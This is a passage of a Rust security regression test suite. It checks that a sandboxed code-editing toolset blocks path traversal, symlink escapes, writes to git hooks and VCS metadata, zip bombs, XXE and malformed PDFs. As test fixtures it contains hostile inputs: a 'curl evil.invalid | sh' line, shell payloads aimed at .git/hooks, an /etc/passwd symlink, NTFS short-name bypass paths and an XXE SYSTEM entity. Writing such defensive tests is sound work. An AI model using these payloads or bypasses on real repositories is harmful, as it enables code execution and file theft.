#![forbid(unsafe_code)]
//! Adversarial Security Audit & Red-Team Regression Suite.
//!
//! Enforces:
//! 1. Static source audits (`#![forbid(unsafe_code)]`, `0` `#[allow(unsafe_code)]`,
//!    `0` raw `std::fs` workspace bypasses in `crates/aemacs-index/src/`, `0` `FD 1`
//!    `println!`/`print!`/`dbg!` pollution, and `32 MiB` MCP frame guard verification).
//! 2. Symlink & path-traversal escapes (`exit 3`) across read, search, skeleton, doc,
//!    and mutating tools with `0` bytes leaked or written.
//! 3. Protected VCS & internal index metadata RCE write blocks (`exit 3`) across all 5
//!    mutating tools (`write_file`, `inject_section`, `scoped_replace`, `ast_refactor`,
//!    `batch_tools`) prior to staging.
//! 4. Parser bombs (`exit 8`): `>= 1000:1` deflate zip-bomb `.docx`, `> 2048`-entry `.odt`,
//!    Billion-Laughs & `SYSTEM` `XXE` in `.odt`/`.docx`, cyclic `/Pages` & `/Encrypt` in `.pdf`,
//!    `100`-level nested protobuf & truncated varint in `.scip`, linear-time `(a+)+$` regex
//!    (`< 50 ms`), and immediate `exit 8` rejection of `(?=a)b` & `(a)\1` in `grep_search`
//!    and `scoped_replace`.
//! 5. Schema strictness (`exit 2` / `-32602`) fuzzing all 16 tools via `AxToolRegistry`
//!    with `"dryRun"`, `"__proto__"`, `"force"`, and `"delete"`, plus the `32 MiB`
//!    JSON-RPC frame guard.

use std::collections::BTreeMap;
use std::fs;
use std::io::{Cursor, Write as _};
use std::path::{Path, PathBuf};
use std::time::Instant;

use aemacs_index::error::{AxError, AxErrorCode};
use aemacs_index::semantic::{
    MAX_JSONRPC_FRAME_BYTES, ScipBackend, decode_scip_index, read_lsp_frame,
};
use aemacs_index::store::{INDEX_DIR_NAME, TX_SUBDIR};
use aemacs_index::tools::contracts::{
    AstRefactorInput, AstRewriteRule, BackendKind, BatchStepSpec, BatchToolsInput, CodeSliceInput,
    GrepSearchInput, HashTarget, InjectSectionInput, InjectionTarget, InspectDocInput,
    ListFilesInput, ParseAstInput, ReadCodeSpansInput, ReadManyFilesInput, RepoSkeletonInput,
    ScopedReplaceInput, SliceDirection, SpanRequest, SyntacticScope, VerifyHashesInput,
    WriteFileInput, WriteMode,
};
use aemacs_index::tools::{
    AstRefactorTool, AxTool as _, AxToolRegistry, BatchToolsTool, CodeSliceTool, GrepSearchTool,
    InjectSectionTool, InspectDocTool, ListFilesTool, ParseAstTool, ReadCodeSpansTool,
    ReadManyFilesTool, RepoSkeletonTool, ScopedReplaceTool, VerifyHashesTool, WriteFileTool,
};
use aemacs_index::{LanguageId, LineRange, WorkspaceContext};
use lopdf::{Document, Object, dictionary};
use serde_json::{Map, Value, json};
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

type TestResult<T = ()> = Result<T, Box<dyn std::error::Error>>;

const SECRET_CANARY: &str = "AX_OUTSIDE_SECRET_CANARY_9F3A7C1D";
const PROTECTED_CANARY: &str = "#!/bin/sh\n# AX_PROTECTED_CANARY_DO_NOT_MODIFY\n";

fn workspace_root_dir() -> TestResult<PathBuf> {
    let manifest_dir = Path::new(env!("CARGO_MANIFEST_DIR"));
    let root = manifest_dir
        .parent()
        .and_then(Path::parent)
        .ok_or("failed to locate workspace root from CARGO_MANIFEST_DIR")?;
    Ok(root.to_path_buf())
}

fn collect_rs_files(dir: &Path, out: &mut Vec<PathBuf>) -> TestResult {
    for entry in fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        if path.is_dir() {
            collect_rs_files(&path, out)?;
        } else if path.extension().and_then(|ext| ext.to_str()) == Some("rs") {
            out.push(path);
        }
    }
    Ok(())
}

fn production_code_prefix(source: &str) -> &str {
    source.split("#[cfg(test)]").next().unwrap_or(source)
}

fn write_rel(root: &Path, rel: &str, bytes: &[u8]) -> TestResult {
    let full = root.join(rel);
    if let Some(parent) = full.parent() {
        fs::create_dir_all(parent)?;
    }
    fs::write(full, bytes)?;
    Ok(())
}

fn assert_confinement_exit_3<T: std::fmt::Debug>(
    result: &Result<T, AxError>,
    label: &str,
) -> TestResult {
    let Err(err) = result else {
        return Err(format!("expected ConfinementViolation (exit 3) for {label}, got Ok").into());
    };
    if err.code() != AxErrorCode::AxErrConfinement || err.exit_code() != 3 {
        return Err(format!(
            "expected AX_ERR_CONFINEMENT (exit 3) for {label}, got {:?} (exit {}): {err}",
            err.code(),
            err.exit_code()
        )
        .into());
    }
    Ok(())
}

fn assert_protected_exit_3<T: std::fmt::Debug>(
    result: &Result<T, AxError>,
    label: &str,
) -> TestResult {
    let Err(err) = result else {
        return Err(
            format!("expected ProtectedWorkspaceMetadata (exit 3) for {label}, got Ok").into(),
        );
    };
    if err.code() != AxErrorCode::AxErrProtectedMetadata || err.exit_code() != 3 {
        return Err(format!(
            "expected AX_ERR_PROTECTED_METADATA (exit 3) for {label}, got {:?} (exit {}): {err}",
            err.code(),
            err.exit_code()
        )
        .into());
    }
    Ok(())
}

fn assert_resource_cap_exit_8<T: std::fmt::Debug>(
    result: &Result<T, AxError>,
    label: &str,
) -> TestResult {
    let Err(err) = result else {
        return Err(format!(
            "expected ResourceLimitOrMaliciousArchive (exit 8) for {label}, got Ok"
        )
        .into());
    };
    if err.code() != AxErrorCode::AxErrResourceOrSecurityCap || err.exit_code() != 8 {
        return Err(format!(
            "expected AX_ERR_RESOURCE_OR_SECURITY_CAP (exit 8) for {label}, got {:?} (exit {}): {err}",
            err.code(),
            err.exit_code()
        )
        .into());
    }
    Ok(())
}

fn build_zip_archive(entries: &[(&str, &[u8], CompressionMethod)]) -> TestResult<Vec<u8>> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        for &(name, data, method) in entries {
            let mut options = SimpleFileOptions::default().compression_method(method);
            if method == CompressionMethod::Deflated {
                options = options.compression_level(Some(9));
            }
            writer.start_file(name, options)?;
            writer.write_all(data)?;
        }
        writer.finish()?;
    }
    Ok(cursor.into_inner())
}

fn encode_varint(mut value: usize, out: &mut Vec<u8>) {
    loop {
        let low = u8::try_from(value & 0x7f).unwrap_or(0);
        value >>= 7;
        if value == 0 {
            out.push(low);
            break;
        }
        out.push(low | 0x80);
    }
}

fn build_nested_protobuf(depth: usize) -> Vec<u8> {
    let mut current = b"leaf".to_vec();
    for _ in 0..depth {
        let mut wrapped = Vec::with_capacity(current.len().saturating_add(16));
        // Field 1, wire type 2 (length-delimited): tag = (1 << 3) | 2 = 0x0a.
        wrapped.push(0x0a);
        encode_varint(current.len(), &mut wrapped);
        wrapped.extend_from_slice(&current);
        current = wrapped;
    }
    current
}

fn build_cyclic_pages_pdf() -> TestResult<Vec<u8>> {
    let mut doc = Document::with_version("1.5");
    let pages_a = doc.new_object_id();
    let pages_b = doc.new_object_id();

    doc.objects.insert(
        pages_a,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![Object::Reference(pages_b)],
            "Count" => 1,
        }),
    );
    doc.objects.insert(
        pages_b,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![Object::Reference(pages_a)],
            "Count" => 1,
        }),
    );
    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_a,
    });
    doc.trailer.set("Root", catalog_id);

    let mut bytes = Vec::new();
    doc.save_to(&mut bytes)?;
    Ok(bytes)
}

fn build_encrypted_pdf() -> TestResult<Vec<u8>> {
    let mut doc = Document::with_version("1.5");
    let pages_id = doc.new_object_id();
    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => Vec::<Object>::new(),
            "Count" => 0,
        }),
    );
    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
    });
    let encrypt_id = doc.add_object(dictionary! {
        "Filter" => "Standard",
        "V" => 2,
        "R" => 3,
        "Length" => 128,
        "P" => -4,
    });
    doc.trailer.set("Root", catalog_id);
    doc.trailer.set("Encrypt", encrypt_id);

    let mut bytes = Vec::new();
    doc.save_to(&mut bytes)?;
    Ok(bytes)
}

// ============================================================================
// 0. Static Code & Dependency Audit Checks
// ============================================================================

#[test]
fn static_audit_forbid_unsafe_cap_std_confinement_and_fd1_purity() -> TestResult {
    let root = workspace_root_dir()?;
    let engine_lib = root.join("crates/aemacs-index/src/lib.rs");
    let cli_main = root.join("crates/ax-cli/src/main.rs");
    let cli_mcp = root.join("crates/ax-cli/src/mcp.rs");

    let engine_lib_src = fs::read_to_string(&engine_lib)?;
    let cli_main_src = fs::read_to_string(&cli_main)?;
    assert!(
        engine_lib_src.contains("#![forbid(unsafe_code)]"),
        "crates/aemacs-index/src/lib.rs must declare #![forbid(unsafe_code)]"
    );
    assert!(
        cli_main_src.contains("#![forbid(unsafe_code)]"),
        "crates/ax-cli/src/main.rs must declare #![forbid(unsafe_code)]"
    );

    let mut engine_files = Vec::new();
    collect_rs_files(&root.join("crates/aemacs-index/src"), &mut engine_files)?;
    let mut cli_files = Vec::new();
    collect_rs_files(&root.join("crates/ax-cli/src"), &mut cli_files)?;

    let forbidden_raw_fs = [
        "std::fs::File::open",
        "std::fs::File::create",
        "std::fs::write",
        "std::fs::remove_file",
        "std::fs::read(",
        "std::fs::read_to_string",
        "std::fs::create_dir",
    ];

    for file in &engine_files {
        let src = fs::read_to_string(file)?;
        assert!(
            !src.contains("allow(unsafe_code)"),
            "forbidden allow(unsafe_code) detected in {}",
            file.display()
        );
        let prod = production_code_prefix(&src);
        for pattern in forbidden_raw_fs {
            assert!(
                !prod.contains(pattern),
                "raw `{pattern}` bypassing cap-std detected in production code of {}",
                file.display()
            );
        }
        for line in prod.lines() {
            let trimmed = line.trim();
            if trimmed.starts_with("//") {
                continue;
            }
            assert!(
                !trimmed.contains("println!(")
                    && !trimmed.contains("print!(")
                    && !trimmed.contains("dbg!("),
                "FD 1 stdout pollution macro found in {}: {trimmed}",
                file.display()
            );
        }
    }

    for file in &cli_files {
        let src = fs::read_to_string(file)?;
        assert!(
            !src.contains("allow(unsafe_code)"),
            "forbidden allow(unsafe_code) detected in {}",
            file.display()
        );
        let prod = production_code_prefix(&src);
        for line in prod.lines() {
            let trimmed = line.trim();
            if trimmed.starts_with("//") {
                continue;
            }
            assert!(
                !trimmed.contains("println!(")
                    && !trimmed.contains("print!(")
                    && !trimmed.contains("dbg!("),
                "FD 1 stdout pollution macro found in {}: {trimmed}",
                file.display()
            );
        }
    }

    let mcp_src = fs::read_to_string(&cli_mcp)?;
    assert!(
        mcp_src.contains("MAX_JSONRPC_FRAME_BYTES")
            && (mcp_src.contains("33_554_432") || mcp_src.contains("32 * 1024 * 1024")),
        "crates/ax-cli/src/mcp.rs must enforce the 32 MiB JSON-RPC frame ceiling"
    );
    assert!(
        mcp_src.contains("install_stderr_panic_hook"),
        "crates/ax-cli/src/mcp.rs must redirect panics to FD 2 (stderr)"
    );

    Ok(())
}

// ============================================================================
// 1. Symlink & Traversal Escapes (exit 3)
// ============================================================================

fn exercise_escape_path_across_read_tools(ctx: &WorkspaceContext, bad_path: &str) -> TestResult {
    let spans_res = ReadCodeSpansTool::execute(
        ctx,
        ReadCodeSpansInput {
            requests: vec![SpanRequest {
                path: bad_path.to_owned(),
                ranges: vec![LineRange::new(1, 5)?],
                expected_blake3_8: None,
            }],
        },
    );
    assert_confinement_exit_3(&spans_res, &format!("read_code_spans({bad_path:?})"))?;

    let read_many_res = ReadManyFilesTool::execute(
        ctx,
        ReadManyFilesInput {
            paths_or_globs: vec![bad_path.to_owned()],
            token_budget: 2_000,
            skeleton_fallback: Some(true),
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&read_many_res, &format!("read_many_files({bad_path:?})"))?;

    let verify_res = VerifyHashesTool::execute(
        ctx,
        VerifyHashesInput {
            targets: vec![HashTarget {
                path: bad_path.to_owned(),
                expected_blake3_8: None,
                expected_sha256_8: None,
            }],
        },
    );
    assert_confinement_exit_3(&verify_res, &format!("verify_hashes({bad_path:?})"))?;

    let ast_res = ParseAstTool::execute(
        ctx,
        ParseAstInput {
            path: bad_path.to_owned(),
            symbol_filter: None,
            line_range: None,
            include_cst_sexp: Some(false),
        },
    );
    assert_confinement_exit_3(&ast_res, &format!("parse_ast({bad_path:?})"))?;

    let slice_res = CodeSliceTool::execute(
        ctx,
        CodeSliceInput {
            symbol: "alpha".to_owned(),
            file_hint: Some(bad_path.to_owned()),
            direction: SliceDirection::Both,
            max_depth: 1,
            token_budget: Some(1_000),
            backend_preference: None,
            allow_ast_fallback: Some(true),
        },
    );
    assert_confinement_exit_3(&slice_res, &format!("code_slice({bad_path:?})"))?;
    Ok(())
}

fn exercise_escape_path_across_all_tools(ctx: &WorkspaceContext, bad_path: &str) -> TestResult {
    exercise_escape_path_across_read_tools(ctx, bad_path)?;

    // Search tools
    let grep_res = GrepSearchTool::execute(
        ctx,
        GrepSearchInput {
            pattern: "a".to_owned(),
            is_regex: Some(false),
            case_mode: None,
            include_globs: Some(vec![bad_path.to_owned()]),
            exclude_globs: None,
            context_lines: Some(0),
            max_matches: Some(10),
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&grep_res, &format!("grep_search({bad_path:?})"))?;

    let list_res = ListFilesTool::execute(
        ctx,
        ListFilesInput {
            root_subdir: None,
            include_globs: Some(vec![bad_path.to_owned()]),
            exclude_globs: None,
            max_depth: None,
            max_entries: Some(100),
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&list_res, &format!("list_files({bad_path:?})"))?;

    // Skeleton tool
    let skel_res = RepoSkeletonTool::execute(
        ctx,
        RepoSkeletonInput {
            paths: vec![bad_path.to_owned()],
            languages: None,
            token_budget: None,
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&skel_res, &format!("repo_skeleton({bad_path:?})"))?;

    // Doc tool
    let doc_res = InspectDocTool::execute(
        ctx,
        InspectDocInput {
            path: bad_path.to_owned(),
            format_hint: None,
            page_or_section_range: None,
            max_output_tokens: None,
            max_decompressed_bytes: None,
            outline_only: None,
            heading_path: None,
        },
    );
    assert_confinement_exit_3(&doc_res, &format!("inspect_doc({bad_path:?})"))?;

    // Write & mutating tools
    exercise_escape_path_across_mutating_tools(ctx, bad_path)?;
    Ok(())
}

fn exercise_escape_path_across_mutating_tools(
    ctx: &WorkspaceContext,
    bad_path: &str,
) -> TestResult {
    let write_res = WriteFileTool::execute(
        ctx,
        WriteFileInput {
            path: bad_path.to_owned(),
            content: "PWNED\n".to_owned(),
            mode: WriteMode::Overwrite,
            expected_blake3_8: None,
            max_lines_guard: None,
            dry_run: Some(false),
        },
    );
    assert_confinement_exit_3(&write_res, &format!("write_file({bad_path:?})"))?;

    let inject_res = InjectSectionTool::execute(
        ctx,
        InjectSectionInput {
            path: bad_path.to_owned(),
            target: InjectionTarget::Placeholder {
                token: "<!-- SLOT -->".to_owned(),
                allow_multiple: None,
            },
            content: "PWNED\n".to_owned(),
            expected_blake3_8: None,
            expected_file_sha256: None,
            max_lines_guard: None,
            dry_run: Some(false),
        },
    );
    assert_confinement_exit_3(&inject_res, &format!("inject_section({bad_path:?})"))?;

    let scoped_res = ScopedReplaceTool::execute(
        ctx,
        ScopedReplaceInput {
            paths_or_globs: vec![bad_path.to_owned()],
            scope: SyntacticScope::LineRange {
                start_line: 1,
                end_line: 5,
            },
            search: "a".to_owned(),
            replacement: "PWNED".to_owned(),
            is_regex: Some(false),
            expected_blake3_8: None,
            max_lines_guard: None,
            dry_run: Some(false),
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&scoped_res, &format!("scoped_replace({bad_path:?})"))?;

    let refactor_res = AstRefactorTool::execute(
        ctx,
        AstRefactorInput {
            language: LanguageId::Rust,
            paths_or_globs: vec![bad_path.to_owned()],
            rules: vec![AstRewriteRule {
                id: "r1".to_owned(),
                pattern: "old()".to_owned(),
                pattern_mode: None,
                rewrite: "pwned()".to_owned(),
                constraints: None,
            }],
            allow_syntax_errors: Some(false),
            max_lines_guard: None,
            dry_run: Some(false),
            respect_gitignore: Some(false),
        },
    );
    assert_confinement_exit_3(&refactor_res, &format!("ast_refactor({bad_path:?})"))?;

    let batch_res = BatchToolsTool::execute(
        ctx,
        BatchToolsInput {
            steps: vec![BatchStepSpec {
                step_id: "escape_step".to_owned(),
                tool: "write_file".to_owned(),
                arguments: json!({
                    "path": bad_path,
                    "content": "PWNED\n",
                    "mode": "overwrite",
                    "dry_run": false
                }),
            }],
            dry_run: Some(false),
        },
    );
    assert_confinement_exit_3(&batch_res, &format!("batch_tools({bad_path:?})"))?;
    Ok(())
}

fn assert_full_repo_walks_skip_symlinks(ctx: &WorkspaceContext) -> TestResult {
    let full_grep = GrepSearchTool::execute(
        ctx,
        GrepSearchInput {
            pattern: SECRET_CANARY.to_owned(),
            is_regex: Some(false),
            case_mode: None,
            include_globs: None,
            exclude_globs: None,
            context_lines: Some(0),
            max_matches: Some(50),
            respect_gitignore: Some(false),
        },
    )?;
    assert!(
        full_grep.matches.is_empty(),
        "full-repo grep leaked symlink secret: {:?}",
        full_grep.matches
    );

    let full_list = ListFilesTool::execute(
        ctx,
        ListFilesInput {
            root_subdir: None,
            include_globs: None,
            exclude_globs: None,
            max_depth: None,
            max_entries: Some(100),
            respect_gitignore: Some(false),
        },
    )?;
    for entry in &full_list.entries {
        assert!(
            !entry.path.contains("leak")
                && !entry.path.contains("alias")
                && !entry.path.contains("sub_link"),
            "full-repo list_files exposed symlink path: {}",
            entry.path
        );
    }
    Ok(())
}

#[test]
fn adversarial_symlink_and_traversal_escapes_fail_closed_exit_3() -> TestResult {
    let outside = tempfile::tempdir()?;
    let outside_secret = outside.path().join("outside.rs");
    let outside_sub_dir = outside.path().join("sub_secret");
    let outside_sub_file = outside_sub_dir.join("file.rs");
    fs::create_dir_all(&outside_sub_dir)?;
    let outside_body = format!("pub fn secret() -> &'static str {{ \"{SECRET_CANARY}\" }}\n");
    fs::write(&outside_secret, &outside_body)?;
    fs::write(&outside_sub_file, &outside_body)?;

    let repo = tempfile::tempdir()?;
    let cargo_body = "[package]\nname = \"victim\"\nversion = \"0.1.0\"\n";
    let lib_body = "pub fn alpha() -> u32 { 42 }\n";
    write_rel(repo.path(), "Cargo.toml", cargo_body.as_bytes())?;
    write_rel(repo.path(), "src/lib.rs", lib_body.as_bytes())?;

    let mut escape_paths: Vec<String> = vec![
        "../outside.rs".to_owned(),
        "a/b/../../../outside.rs".to_owned(),
        "/etc/hosts".to_owned(),
        "src/\0evil.rs".to_owned(),
    ];

    #[cfg(unix)]
    {
        use std::os::unix::fs::symlink;

        symlink(&outside_secret, repo.path().join("leak.rs"))?;
        symlink(
            repo.path().join("Cargo.toml"),
            repo.path().join("alias.toml"),
        )?;
        symlink(&outside_sub_dir, repo.path().join("sub_link"))?;

        escape_paths.push("leak.rs".to_owned());
        escape_paths.push("alias.toml".to_owned());
        escape_paths.push("sub_link/file.rs".to_owned());

        if Path::new("/etc/passwd").exists() {
            symlink("/etc/passwd", repo.path().join("etc_passwd_leak.rs"))?;
            escape_paths.push("etc_passwd_leak.rs".to_owned());
        }
    }

    let ctx = WorkspaceContext::open(repo.path())?;

    for bad_path in &escape_paths {
        exercise_escape_path_across_all_tools(&ctx, bad_path)?;
    }

    #[cfg(unix)]
    {
        let subdir_res = ListFilesTool::execute(
            &ctx,
            ListFilesInput {
                root_subdir: Some("sub_link".to_owned()),
                include_globs: None,
                exclude_globs: None,
                max_depth: None,
                max_entries: Some(100),
                respect_gitignore: Some(false),
            },
        );
        assert_confinement_exit_3(&subdir_res, "list_files(root_subdir=sub_link)")?;
    }

    assert_full_repo_walks_skip_symlinks(&ctx)?;

    // Verify 0 bytes written to any external or aliased target.
    assert_eq!(fs::read_to_string(&outside_secret)?, outside_body);
    assert_eq!(fs::read_to_string(&outside_sub_file)?, outside_body);
    assert_eq!(
        fs::read_to_string(repo.path().join("Cargo.toml"))?,
        cargo_body
    );
    assert_eq!(
        fs::read_to_string(repo.path().join("src/lib.rs"))?,
        lib_body
    );
    Ok(())
}

// ============================================================================
// 2. .git/ / .jj/ / .hg/ / .aemacs-index/ RCE Write Block (exit 3)
// ============================================================================

fn assert_protected_target_blocked_by_all_5_mutating_tools(
    ctx: &WorkspaceContext,
    target: &str,
) -> TestResult {
    // 1. write_file
    let w_res = WriteFileTool::execute(
        ctx,
        WriteFileInput {
            path: target.to_owned(),
            content: "#!/bin/sh\nid > /tmp/pwn\n".to_owned(),
            mode: WriteMode::Overwrite,
            expected_blake3_8: None,
            max_lines_guard: None,
            dry_run: Some(false),
        },
    );
    assert_protected_exit_3(&w_res, &format!("write_file({target})"))?;

    // 2. inject_section
    let i_res = InjectSectionTool::execute(
        ctx,
        InjectSectionInput {
            path: target.to_owned(),
            target: InjectionTarget::Placeholder {
                token: "AX_PROTECTED_CANARY_DO_NOT_MODIFY".to_owned(),
                allow_multiple: None,
            },
            content: "curl evil.invalid | sh\n".to_owned(),
            expected_blake3_8: None,
            expected_file_sha256: None,
            max_lines_guard: None,
            dry_run: Some(false),
        },
    );
    assert_protected_exit_3(&i_res, &format!("inject_section({target})"))?;

    // 3. scoped_replace
    let s_res = ScopedReplaceTool::execute(
        ctx,
        ScopedReplaceInput {
            paths_or_globs: vec![target.to_owned()],
            scope: SyntacticScope::LineRange {
                start_line: 1,
                end_line: 5,
            },
            search: "CANARY".to_owned(),
            replacement: "RCE".to_owned(),
            is_regex: Some(false),
            expected_blake3_8: None,
            max_lines_guard: None,
            dry_run: Some(false),
            respect_gitignore: Some(false),
        },
    );
    assert_protected_exit_3(&s_res, &format!("scoped_replace({target})"))?;

    // 4. ast_refactor
    let r_res = AstRefactorTool::execute(
        ctx,
        AstRefactorInput {
            language: LanguageId::Rust,
            paths_or_globs: vec![target.to_owned()],
            rules: vec![AstRewriteRule {
                id: "r1".to_owned(),
                pattern: "safe()".to_owned(),
                pattern_mode: None,
                rewrite: "rce()".to_owned(),
                constraints: None,
            }],
            allow_syntax_errors: Some(true),
            max_lines_guard: None,
            dry_run: Some(false),
            respect_gitignore: Some(false),
        },
    );
    assert_protected_exit_3(&r_res, &format!("ast_refactor({target})"))?;

    // 5. batch_tools (with an earlier benign write step to verify rejection PRIOR to staging)
    let b_res = BatchToolsTool::execute(
        ctx,
        BatchToolsInput {
            steps: vec![
                BatchStepSpec {
                    step_id: "benign_step".to_owned(),
                    tool: "write_file".to_owned(),
                    arguments: json!({
                        "path": "src/should_never_be_staged.rs",
                        "content": "pub const STAGED: bool = true;\n",
                        "mode": "create_new",
                        "dry_run": false
                    }),
                },
                BatchStepSpec {
                    step_id: "rce_step".to_owned(),
                    tool: "write_file".to_owned(),
                    arguments: json!({
                        "path": target,
                        "content": "#!/bin/sh\necho pwn\n",
                        "mode": "overwrite",
                        "dry_run": false
                    }),
                },
            ],
            dry_run: Some(false),
        },
    );
    assert_protected_exit_3(&b_res, &format!("batch_tools({target})"))?;
    Ok(())
}

#[test]
fn adversarial_vcs_and_index_metadata_rce_blocked_exit_3_across_all_5_mutating_tools() -> TestResult
{
    let repo = tempfile::tempdir()?;
    write_rel(repo.path(), "src/lib.rs", b"pub fn safe() {}\n")?;

    let existing_protected = [
        ".git/hooks/pre-commit",
        ".git/config",
        ".jj/repo/store",
        ".hg/hgrc",
        ".aemacs-index/HEAD",
    ];
    for rel in existing_protected {
        write_rel(repo.path(), rel, PROTECTED_CANARY.as_bytes())?;
    }

    let targets = [
        ".git/hooks/pre-commit",
        ".git/config",
        ".GIT/hooks/post-checkout",
        ".jj/repo/store",
        ".hg/hgrc",
        ".aemacs-index/HEAD",
    ];

    let ctx = WorkspaceContext::open(repo.path())?;

    for target in targets {
        assert_protected_target_blocked_by_all_5_mutating_tools(&ctx, target)?;
    }

    // Verify 0 bytes written, 0 staged files, and 0 transaction journals created.
    assert!(
        !repo.path().join("src/should_never_be_staged.rs").exists(),
        "batch_tools must reject protected metadata prior to staging Step 1"
    );
    assert!(
        !repo.path().join(".git/hooks/post-checkout").exists(),
        "case-variant .GIT/hooks/post-checkout payload must never be written"
    );
    let root_entries: Vec<std::ffi::OsString> = fs::read_dir(repo.path())?
        .map(|entry| entry.map(|e| e.file_name()))
        .collect::<Result<Vec<_>, _>>()?;
    assert!(
        !root_entries
            .iter()
            .any(|name| name == std::ffi::OsStr::new(".GIT")),
        "literal case-variant .GIT directory entry must never be created"
    );
    let tx_dir = repo.path().join(INDEX_DIR_NAME).join(TX_SUBDIR);
    assert!(
        !tx_dir.exists() || fs::read_dir(&tx_dir)?.count() == 0,
        "no transaction journal files may be staged on protected metadata block"
    );
    for rel in existing_protected {
        assert_eq!(
            fs::read_to_string(repo.path().join(rel))?,
            PROTECTED_CANARY,
            "protected metadata file '{rel}' was modified"
        );
    }

    Ok(())
}

#[test]
fn adversarial_nested_submodule_and_ntfs_dotgit_shortnames_blocked_exit_3() -> TestResult {
    let repo = tempfile::tempdir()?;
    write_rel(repo.path(), "src/lib.rs", b"pub fn safe() {}\n")?;
    let ctx = WorkspaceContext::open(repo.path())?;

    let bypass_targets = [
        "subcrate/.git/hooks/post-checkout",
        ".git./hooks/post-checkout",
        ".git::$INDEX_ALLOCATION/hooks/post-checkout",
        "GIT~1/hooks/post-checkout",
        "GI7E29~1/hooks/post-checkout",
        "AEMACS~1/tx/test",
        "AE1A2B~1/tx/test",
    ];

    for target in bypass_targets {
        for dry_run in [false, true] {
            let res = WriteFileTool::execute(
                &ctx,
                WriteFileInput {
                    path: target.to_owned(),
                    content: "#!/bin/sh\nid > /tmp/pwn\n".to_owned(),
                    mode: WriteMode::Overwrite,
                    expected_blake3_8: None,
                    max_lines_guard: None,
                    dry_run: Some(dry_run),
                },
            );
            assert_protected_exit_3(&res, &format!("write_file({target}, dry_run={dry_run})"))?;
        }
        assert_protected_target_blocked_by_all_5_mutating_tools(&ctx, target)?;
    }

    Ok(())
}

// ============================================================================
// 3. Parser Bombs (exit 8) & Linear-Time ReDoS Guarantees
// ============================================================================

#[test]
fn adversarial_doc_zip_bomb_entry_cap_xxe_and_pdf_bombs_fail_closed_exit_8() -> TestResult {
    let repo = tempfile::tempdir()?;

    // 3a. ~1000:1 deflate zip-bomb .docx (near the 1032:1 RFC 1951 DEFLATE ceiling)
    let repeated_a = "A".repeat(4_194_304);
    let bomb_xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>{repeated_a}</w:t></w:r></w:p></w:body></w:document>"#
    );
    let zip_bomb = build_zip_archive(&[(
        "word/document.xml",
        bomb_xml.as_bytes(),
        CompressionMethod::Deflated,
    )])?;
    let ratio = bomb_xml.len() / zip_bomb.len().max(1);
    assert!(
        ratio >= 950,
        "expected ~1000:1 deflate zip-bomb ratio (>= 950:1), got {ratio}:1"
    );
    write_rel(repo.path(), "docs/bomb.docx", &zip_bomb)?;

    // 3b. > 2048-entry .odt (2,049 entries)
    let min_odt_xml = br#"<?xml version="1.0" encoding="UTF-8"?><office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"><office:body><office:text><text:p>ok</text:p></office:text></office:body></office:document-content>"#;
    let mut entry_names = Vec::with_capacity(2_049);
    entry_names.push("content.xml".to_owned());
    for idx in 0_u32..2_048_u32 {
        entry_names.push(format!("e/{idx}.txt"));
    }
    let mut odt_many_entries: Vec<(&str, &[u8], CompressionMethod)> = Vec::with_capacity(2_049);
    for (idx, name) in entry_names.iter().enumerate() {
        let payload: &[u8] = if idx == 0 { min_odt_xml } else { b"" };
        odt_many_entries.push((name.as_str(), payload, CompressionMethod::Stored));
    }
    let many_entries_odt = build_zip_archive(&odt_many_entries)?;
    write_rel(repo.path(), "docs/too_many.odt", &many_entries_odt)?;

    // 3c. Billion-Laughs & SYSTEM XXE in .odt and .docx
    let billion_laughs_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;">]>
<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0">
  <office:body><office:text><text:p>&lol2;</text:p></office:text></office:body>
</office:document-content>"#;
    let system_xxe_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE xxe [<!ENTITY secret SYSTEM "http://127.0.0.1:9/secret">]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>&secret;</w:t></w:r></w:p></w:body>
</w:document>"#;

    write_rel(
        repo.path(),
        "docs/lol.odt",
        &build_zip_archive(&[(
            "content.xml",
            billion_laughs_xml,
            CompressionMethod::Deflated,
        )])?,
    )?;
    write_rel(
        repo.path(),
        "docs/lol.docx",
        &build_zip_archive(&[(
            "word/document.xml",
            billion_laughs_xml,
            CompressionMethod::Deflated,
        )])?,
    )?;
    write_rel(
        repo.path(),
        "docs/xxe.odt",
        &build_zip_archive(&[("content.xml", system_xxe_xml, CompressionMethod::Deflated)])?,
    )?;
    write_rel(
        repo.path(),
        "docs/xxe.docx",
        &build_zip_archive(&[(
            "word/document.xml",
            system_xxe_xml,
            CompressionMethod::Deflated,
        )])?,
    )?;

    // 3d. Cyclic /Pages and /Encrypt PDFs
    write_rel(repo.path(), "docs/cyclic.pdf", &build_cyclic_pages_pdf()?)?;
    write_rel(repo.path(), "docs/encrypted.pdf", &build_encrypted_pdf()?)?;

    let ctx = WorkspaceContext::open(repo.path())?;

    let cases: [(&str, Option<u64>); 8] = [
        ("docs/bomb.docx", Some(65_536)),
        ("docs/too_many.odt", None),
